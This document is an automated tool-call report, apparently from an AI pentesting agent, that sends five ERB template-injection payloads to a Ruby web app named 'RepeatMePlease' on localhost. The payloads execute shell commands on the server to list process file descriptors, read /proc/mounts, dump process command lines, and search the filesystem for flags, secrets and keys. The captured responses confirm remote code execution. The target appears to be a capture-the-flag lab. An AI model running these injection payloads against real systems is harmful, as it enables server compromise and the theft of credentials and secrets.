# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-5
- **Identifier**: rce_proc_fd_overlay_grep
- **Call ID**: 3JP3GY1EIGs6Je0LN7T5glBiG6h

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 3
delay-seconds: 0
https: auto
max-body-size: 4096
method: POST
packet: |-
    POST /generate HTTP/1.1
    Host: 127.0.0.1:4567
    Content-Type: application/x-www-form-urlencoded
    User-Agent: Mozilla/5.0

    sentence={{PATH}}&number=1
paths: |-
    %3C%25%3D+%60ls+-la+%2Fproc%2F1%2Ffd%2F+2%3E%2Fdev%2Fnull%60+%25%3E
    %3C%25%3D+%60cat+%2Fproc%2Fmounts+2%3E%2Fdev%2Fnull+%7C+head+-30%60+%25%3E
    %3C%25%3D+%60grep+-r+%27flag%7B%27+%2Fetc+%2Fvar+%2Fusr+%2Fopt+%2Froot+%2Fhome+%2Frun+%2Fsrv+2%3E%2Fdev%2Fnull+%7C+head+-20%60+%25%3E
    %3C%25%3D+%60for+p+in+%2Fproc%2F*%2Fcmdline%3B+do+echo+%22%24p%3A+%22%3B+tr+%27%5C0%27+%27+%27+%3C+%24p+2%3E%2Fdev%2Fnull%3B+done+%7C+head+-40%60+%25%3E
    %3C%25%3D+%60find+%2F-maxdepth+3+%5C(++-name+%27flag%2A%27+-o+-name+%27%2Aflag%2A%27+-o+-name+%27%2Asecret%2A%27+-o+-name+%27%2Akey%2A%27+%5C)+-not+-path+%27%2Fproc%2F%2A%27+-not+-path+%27%2Fsys%2F%2A%27+2%3E%2Fdev%2Fnull%60+%25%3E
redirect-times: 0
timeout: 30
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 3, Delay: 0.00s, Timeout: 30s
[info] Starting concurrent batch requests...
[info] [1/5] %3C%25%3D+%60ls+-la+%2Fproc%2F1%2Ffd%2F+2%3E%2Fdev%2Fnull%60+%25%3E -> Status: 200, Size: 3206 bytes
[info] [2/5] %3C%25%3D+%60cat+%2Fproc%2Fmounts+2%3E%2Fdev%2Fnull+%7C+head+-30%60+%25%3E -> Status: 200, Size: 4805 bytes
[info] [5/5] %3C%25%3D+%60find+%2F-maxdepth+3+%5C(++-name+%27flag%2A%27+-o+-name+%27%2Aflag%2A%27+-o+-name+%27%2Asecret%2A%27+-o+-name+%27%2Akey%2A%27+%5C)+-not+-path+%27%2Fproc%2F%2A%27+-not+-path+%27%2Fsys%2F%2A%27+2%3E%2Fdev%2Fnull%60+%25%3E -> Status: 200, Size: 1741 bytes
[info] [4/5] %3C%25%3D+%60for+p+in+%2Fproc%2F*%2Fcmdline%3B+do+echo+%22%24p%3A+%22%3B+tr+%27%5C0%27+%27+%27+%3C+%24p+2%3E%2Fdev%2Fnull%3B+done+%7C+head+-40%60+%25%3E -> Status: 500, Size: 147770 bytes
[info] [3/5] %3C%25%3D+%60grep+-r+%27flag%7B%27+%2Fetc+%2Fvar+%2Fusr+%2Fopt+%2Froot+%2Fhome+%2Frun+%2Fsrv+2%3E%2Fdev%2Fnull+%7C+head+-20%60+%25%3E -> Status: 200, Size: 1741 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2226289642.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #1 ---
Path: %3C%25%3D+%60ls+-la+%2Fproc%2F1%2Ffd%2F+2%3E%2Fdev%2Fnull%60+%25%3E
Status: 200
Size: 3206 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 1; mode=block
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Content-Length: 3206

<!doctype html>
<html lang="en">
  <head> 
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
 
    <link href="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css" rel="stylesheet">

    <title>RepeatMePlease</title>
  </head>
  <body> 
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
      <a class="navbar-brand" href="#">RepeatMePlease</a>
      <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarNav" aria-controls="navbarNav" aria-expanded="false" aria-label="Toggle navigation">
        <span class="navbar-toggler-icon"></span>
      </button>
      <div class="collapse navbar-collapse" id="navbarNav">
        <ul class="navbar-nav ml-auto">
          <li class="nav-item">
            <a class="nav-link" href="/">Home</a>
          </li>
        </ul>
      </div>
    </nav>
 
    <div class="container mt-5">
      <div class="row">
        <div class="col-md-6 offset-md-3">
          <div class="card">
            <div class="card-header">
              Generated your sentence for 1 times
            </div>
            <div class="card-body">
              
                <p>total 0
dr-x------ 2 root root  0 Sep 16 08:38 .
dr-xr-xr-x 9 root root  0 Sep 16 08:31 ..
lrwx------ 1 root root 64 Sep 16 08:38 0 -> /dev/null
l-wx------ 1 root root 64 Sep 16 08:38 1 -> pipe:[626655]
lr-x------ 1 root root 64 Sep 16 08:38 10 -> pipe:[641312]
l-wx------ 1 root root 64 Sep 16 08:38 11 -> pipe:[641312]
lrwx------ 1 root root 64 Sep 16 08:38 12 -> socket:[638767]
lr-x------ 1 root root 64 Sep 16 08:38 13 -> pipe:[650536]
lrwx------ 1 root root 64 Sep 16 08:38 14 -> socket:[652477]
lr-x------ 1 root root 64 Sep 16 08:53 15 -> pipe:[633690]
lrwx------ 1 root root 64 Sep 16 08:53 16 -> socket:[638768]
lr-x------ 1 root root 64 Sep 16 08:53 17 -> pipe:[635786]
lrwx------ 1 root root 64 Sep 16 08:53 18 -> socket:[638769]
lr-x------ 1 root root 64 Sep 16 08:53 19 -> pipe:[633714]
l-wx------ 1 root root 64 Sep 16 08:38 2 -> pipe:[626656]
l-wx------ 1 root root 64 Sep 16 08:53 20 -> pipe:[633714]
lr-x------ 1 root root 64 Sep 16 08:53 21 -> pipe:[633715]
l-wx------ 1 root root 64 Sep 16 08:53 22 -> pipe:[633715]
lrwx------ 1 root root 64 Sep 16 08:38 3 -> anon_inode:[eventfd]
lrwx------ 1 root root 64 Sep 16 08:38 4 -> anon_inode:[eventfd]
lr-x------ 1 root root 64 Sep 16 08:38 5 -> /app/app.rb
lrwx------ 1 root root 64 Sep 16 08:38 6 -> socket:[641310]
lr-x------ 1 root root 64 Sep 16 08:38 7 -> pipe:[641311]
l-wx------ 1 root root 64 Sep 16 08:38 8 -> pipe:[641311]
lrwx------ 1 root root 64 Sep 16 08:38 9 -> anon_inode:[eventpoll]
</p>
                <hr>
              
            </div>
          </div>
        </div>
      </div>
    </div>

    <!-- Optional JavaScript -->
    <!-- jQuery first, then Popper.js, then Bootstrap JS -->
    <script src="https://code.jquery.com/jquery-3.5.1.slim.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/@popperjs/core@2.5.4/dist/umd/popper.min.js"></script>
    <script src="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/js/bootstrap.min.js"></script>
  </body>
</html>


 


--- Request #2 ---
Path: %3C%25%3D+%60cat+%2Fproc%2Fmounts+2%3E%2Fdev%2Fnull+%7C+head+-30%60+%25%3E
Status: 200
Size: 4805 bytes
HTTPS: false
Response (truncated to 4096 bytes):
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 1; mode=block
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Content-Length: 4805

<!doctype html>
<html lang="en">
  <head> 
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
 
    <link href="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css" rel="stylesheet">

    <title>RepeatMePlease</title>
  </head>
  <body> 
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
      <a class="navbar-brand" href="#">RepeatMePlease</a>
      <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarNav" aria-controls="navbarNav" aria-expanded="false" aria-label="Toggle navigation">
        <span class="navbar-toggler-icon"></span>
      </button>
      <div class="collapse navbar-collapse" id="navbarNav">
        <ul class="navbar-nav ml-auto">
          <li class="nav-item">
            <a class="nav-link" href="/">Home</a>
          </li>
        </ul>
      </div>
    </nav>
 
    <div class="container mt-5">
      <div class="row">
        <div class="col-md-6 offset-md-3">
          <div class="card">
            <div class="card-header">
              Generated your sentence for 1 times
            </div>
            <div class="card-body">
              
                <p>overlay / overlay rw,relatime,lowerdir=/var/lib/docker/overlay2/l/H6FYO34O7ZKW2ZLQPHJXNPIOTO:/var/lib/docker/overlay2/l/XHF6WHBILVRPK2DYTZY7RHBMXO:/var/lib/docker/overlay2/l/ALWRRDQKWSDIATS6VTW2DN4T4I:/var/lib/docker/overlay2/l/FWVMGIG6GRCJAVJZAU36UQBIVN:/var/lib/docker/overlay2/l/FIYX3S5W6MSH2AF4DPJFYT3LWZ:/var/lib/docker/overlay2/l/UGECQYUILBVSNE6UJUO3IPV4U3:/var/lib/docker/overlay2/l/KDHDGHCJ5YIWXLQDCWK2E5CUWM:/var/lib/docker/overlay2/l/PMB7J2DKMARJFVPZA3MOTMBB4M:/var/lib/docker/overlay2/l/G6WR3SBCRCDBKLPPQQ7Z65CV5L:/var/lib/docker/overlay2/l/GQ3CHRQK4WHJ6UH5CMVIZ2EMA2:/var/lib/docker/overlay2/l/NRNPIONEKBFGI475AFTWWCQOCD:/var/lib/docker/overlay2/l/QIXZLN7T6Z6BYCWTY2YBVZT2P6:/var/lib/docker/overlay2/l/2XFZETLIVQOH3QEOG3X6NNHB7W:/var/lib/docker/overlay2/l/V55IKLEIJGSLOP6LEIKXAIW6IT,upperdir=/var/lib/docker/overlay2/1bb55140a04073adc8116093aa992207707c263bdc2b400cc3d8e3596cdb60b6/diff,workdir=/var/lib/docker/overlay2/1bb55140a04073adc8116093aa992207707c263bdc2b400cc3d8e3596cdb60b6/work 0 0
proc /proc proc rw,nosuid,nodev,noexec,relatime 0 0
tmpfs /dev tmpfs rw,nosuid,size=65536k,mode=755,inode64 0 0
devpts /dev/pts devpts rw,nosuid,noexec,relatime,gid=5,mode=620,ptmxmode=666 0 0
sysfs /sys sysfs ro,nosuid,nodev,noexec,relatime 0 0
tmpfs /sys/fs/cgroup tmpfs rw,nosuid,nodev,noexec,relatime,mode=755,inode64 0 0
cgroup /sys/fs/cgroup/systemd cgroup ro,nosuid,nodev,noexec,relatime,xattr,name=systemd 0 0
cgroup /sys/fs/cgroup/devices cgroup ro,nosuid,nodev,noexec,relatime,devices 0 0
cgroup /sys/fs/cgroup/cpu,cpuacct cgroup ro,nosuid,nodev,noexec,relatime,cpu,cpuacct 0 0
cgroup /sys/fs/cgroup/blkio cgroup ro,nosuid,nodev,noexec,relatime,blkio 0 0
cgroup /sys/fs/cgroup/memory cgroup ro,nosuid,nodev,noexec,relatime,memory 0 0
cgroup /sys/fs/cgroup/misc cgroup ro,nosuid,nodev,noexec,relatime,misc 0 0
cgroup /sys/fs/cgroup/net_cls,net_prio cgroup ro,nosuid,nodev,noexec,relatime,net_cls,net_prio 0 0
cgroup /sys/fs/cgroup/perf_event cgroup ro,nosuid,nodev,noexec,relatime,perf_event 0 0
cgroup /sys/fs/cgroup/cpuset cgroup ro,nosuid,nodev,noexec,relatime,cpuset 0 0
cgroup /sys/fs/cgroup/hugetlb cgroup ro,nosuid,nodev,noexec,relatime,hugetlb 0 0
cgroup /sys/fs/cgroup/rdma cgroup ro,nosuid,nodev,noexec,relatime,rdma 0 0
cgroup /sys/fs/cgroup/freezer cgroup ro,nosuid,nodev,noexec,relatime,freezer 0 0
cgroup /sys/fs/cgroup/pids cgroup ro,nosuid,nodev,noexec,relatime,pids 0 0
mqueue /dev/mqueue mqueue rw,nosuid,nodev,noexec,relatime 0 0
shm /dev/shm tmpfs rw,nosuid,nodev,noexec,relatime,size=65536k,inode64 0 0
/dev/sda3 /etc/resolv.conf ext4 rw,relatime,errors=remount-ro 0 0
/dev/sda3 /etc/hostname ext4 rw,relatime,errors=remount-ro 0 0
/dev/sda3 /etc/hos
... (truncated)

--- Request #5 ---
Path: %3C%25%3D+%60find+%2F-maxdepth+3+%5C(++-name+%27flag%2A%27+-o+-name+%27%2Aflag%2A%27+-o+-name+%27%2Asecret%2A%27+-o+-name+%27%2Akey%2A%27+%5C)+-not+-path+%27%2Fproc%2F%2A%27+-not+-path+%27%2Fsys%2F%2A%27+2%3E%2Fdev%2Fnull%60+%25%3E
Status: 200
Size: 1741 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 1; mode=block
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Content-Length: 1741

<!doctype html>
<html lang="en">
  <head> 
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
 
    <link href="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css" rel="stylesheet">

    <title>RepeatMePlease</title>
  </head>
  <body> 
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
      <a class="navbar-brand" href="#">RepeatMePlease</a>
      <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarNav" aria-controls="navbarNav" aria-expanded="false" aria-label="Toggle navigation">
        <span class="navbar-toggler-icon"></span>
      </button>
      <div class="collapse navbar-collapse" id="navbarNav">
        <ul class="navbar-nav ml-auto">
          <li class="nav-item">
            <a class="nav-link" href="/">Home</a>
          </li>
        </ul>
      </div>
    </nav>
 
    <div class="container mt-5">
      <div class="row">
        <div class="col-md-6 offset-md-3">
          <div class="card">
            <div class="card-header">
              Generated your sentence for 1 times
            </div>
            <div class="card-body">
              
                <p></p>
                <hr>
              
            </div>
          </div>
        </div>
      </div>
    </div>

    <!-- Optional JavaScript -->
    <!-- jQuery first, then Popper.js, then Bootstrap JS -->
    <script src="https://code.jquery.com/jquery-3.5.1.slim.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/@popperjs/core@2.5.4/dist/umd/popper.min.js"></script>
    <script src="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/js/bootstrap.min.js"></script>
  </body>
</html>


 


--- Request #4 ---
Path: %3C%25%3D+%60for+p+in+%2Fproc%2F*%2Fcmdline%3B+do+echo+%22%24p%3A+%22%3B+tr+%27%5C0%27+%27+%27+%3C+%24p+2%3E%2Fdev%2Fnull%3B+done+%7C+head+-40%60+%25%3E
Status: 500
Size: 147770 bytes
HTTPS: false
Response (truncated to 4096 bytes):
HTTP/1.1 500 Internal Server Error
Content-Type: text/html
Content-Length: 147770

<!DOCTYPE html>
<html>
<head>
  <meta http-equiv="Content-Type" content="text/html; charset=utf-8"/>
  <title>ArgumentError at &#x2F;generate</title>

  <script type="text/javascript">
  //<!--
  function toggle(id) {
    var pre  = document.getElementById("pre-" + id);
    var post = document.getElementById("post-" + id);
    var context = document.getElementById("context-" + id);

    if (pre.style.display == 'block') {
      pre.style.display = 'none';
      post.style.display = 'none';
      context.style.background = "none";
    } else {
      pre.style.display = 'block';
      post.style.display = 'block';
      context.style.background = "#fffed9";
    }
  }

  function toggleBacktrace(){
    var bt = document.getElementById("backtrace");
    var toggler = document.getElementById("expando");

    if (bt.className == 'condensed') {
      bt.className = 'expanded';
      toggler.innerHTML = "(condense)";
    } else {
      bt.className = 'condensed';
      toggler.innerHTML = "(expand)";
    }
  }
  //-->
  </script>

<style type="text/css" media="screen">
  *                   {margin: 0; padding: 0; border: 0; outline: 0;}
  div.clear           {clear: both;}
  body                {background: #EEEEEE; margin: 0; padding: 0;
                       font-family: 'Lucida Grande', 'Lucida Sans Unicode',
                       'Garuda';}
  code                {font-family: 'Lucida Console', monospace;
                       font-size: 12px;}
  li                  {height: 18px;}
  ul                  {list-style: none; margin: 0; padding: 0;}
  ol:hover            {cursor: pointer;}
  ol li               {white-space: pre;}
  #explanation        {font-size: 12px; color: #666666;
                       margin: 20px 0 0 100px;}
/* WRAP */
  #wrap               {width: 1000px; background: #FFFFFF; margin: 0 auto;
                       padding: 30px 50px 20px 50px;
                       border-left: 1px solid #DDDDDD;
                       border-right: 1px solid #DDDDDD;}
/* HEADER */
  #header             {margin: 0 auto 25px auto;}
  #header img         {float: left;}
  #header #summary    {float: left; margin: 12px 0 0 20px; width:660px;
                       font-family: 'Lucida Grande', 'Lucida Sans Unicode';}
  h1                  {margin: 0; font-size: 36px; color: #981919;}
  h2                  {margin: 0; font-size: 22px; color: #333333;}
  #header ul          {margin: 0; font-size: 12px; color: #666666;}
  #header ul li strong{color: #444444;}
  #header ul li       {display: inline; padding: 0 10px;}
  #header ul li.first {padding-left: 0;}
  #header ul li.last  {border: 0; padding-right: 0;}
/* BODY */
  #backtrace,
  #get,
  #post,
  #cookies,
  #rack               {width: 980px; margin: 0 auto 10px auto;}
  p#nav               {float: right; font-size: 14px;}
/* BACKTRACE */
  a#expando           {float: left; padding-left: 5px; color: #666666;
                      font-size: 14px; text-decoration: none; cursor: pointer;}
  a#expando:hover     {text-decoration: underline;}
  h3                  {float: left; width: 100px; margin-bottom: 10px;
                       color: #981919; font-size: 14px; font-weight: bold;}
  #nav a              {color: #666666; text-decoration: none; padding: 0 5px;}
  #backtrace li.frame-info {background: #f7f7f7; padding-left: 10px;
                           font-size: 12px; color: #333333;}
  #backtrace ul       {list-style-position: outside; border: 1px solid #E9E9E9;
                       border-bottom: 0;}
  #backtrace ol       {width: 920px; margin-left: 50px;
                       font: 10px 'Lucida Console', monospace; color: #666666;}
  #backtrace ol li    {border: 0; border-left: 1px solid #E9E9E9;
                       padding: 2px 0;}
  #backtrace ol code  {font-size: 10px; color: #555555; padding-left: 5px;}
  #backtrace-ul li    {border-bottom: 1px solid #E9E9E9; height: auto;
                       padding: 3px 0;}
  #backtrace-ul .code {padding: 6px 0 4px 0;}
  #backtra
... (truncated)

--- Request #3 ---
Path: %3C%25%3D+%60grep+-r+%27flag%7B%27+%2Fetc+%2Fvar+%2Fusr+%2Fopt+%2Froot+%2Fhome+%2Frun+%2Fsrv+2%3E%2Fdev%2Fnull+%7C+head+-20%60+%25%3E
Status: 200
Size: 1741 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 1; mode=block
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Content-Length: 1741

<!doctype html>
<html lang="en">
  <head> 
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
 
    <link href="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css" rel="stylesheet">

    <title>RepeatMePlease</title>
  </head>
  <body> 
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
      <a class="navbar-brand" href="#">RepeatMePlease</a>
      <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarNav" aria-controls="navbarNav" aria-expanded="false" aria-label="Toggle navigation">
        <span class="navbar-toggler-icon"></span>
      </button>
      <div class="collapse navbar-collapse" id="navbarNav">
        <ul class="navbar-nav ml-auto">
          <li class="nav-item">
            <a class="nav-link" href="/">Home</a>
          </li>
        </ul>
      </div>
    </nav>
 
    <div class="container mt-5">
      <div class="row">
        <div class="col-md-6 offset-md-3">
          <div class="card">
            <div class="card-header">
              Generated your sentence for 1 times
            </div>
            <div class="card-body">
              
                <p></p>
                <hr>
              
            </div>
          </div>
        </div>
      </div>
    </div>

    <!-- Optional JavaScript -->
    <!-- jQuery first, then Popper.js, then Bootstrap JS -->
    <script src="https://code.jquery.com/jquery-3.5.1.slim.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/@popperjs/core@2.5.4/dist/umd/popper.min.js"></script>
    <script src="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/js/bootstrap.min.js"></script>
  </body>
</html>


 



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      %3C%25%3D+%60ls+-la+%2Fproc%2F1%2Ffd%2F+2%3E%...   200      3206      
[info] 2      %3C%25%3D+%60cat+%2Fproc%2Fmounts+2%3E%2Fdev%...   200      4805      
[info] 5      %3C%25%3D+%60find+%2F-maxdepth+3+%5C(++-name+...   200      1741      
[info] 4      %3C%25%3D+%60for+p+in+%2Fproc%2F*%2Fcmdline%3...   500      147770    
[info] 3      %3C%25%3D+%60grep+-r+%27flag%7B%27+%2Fetc+%2F...   200      1741      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
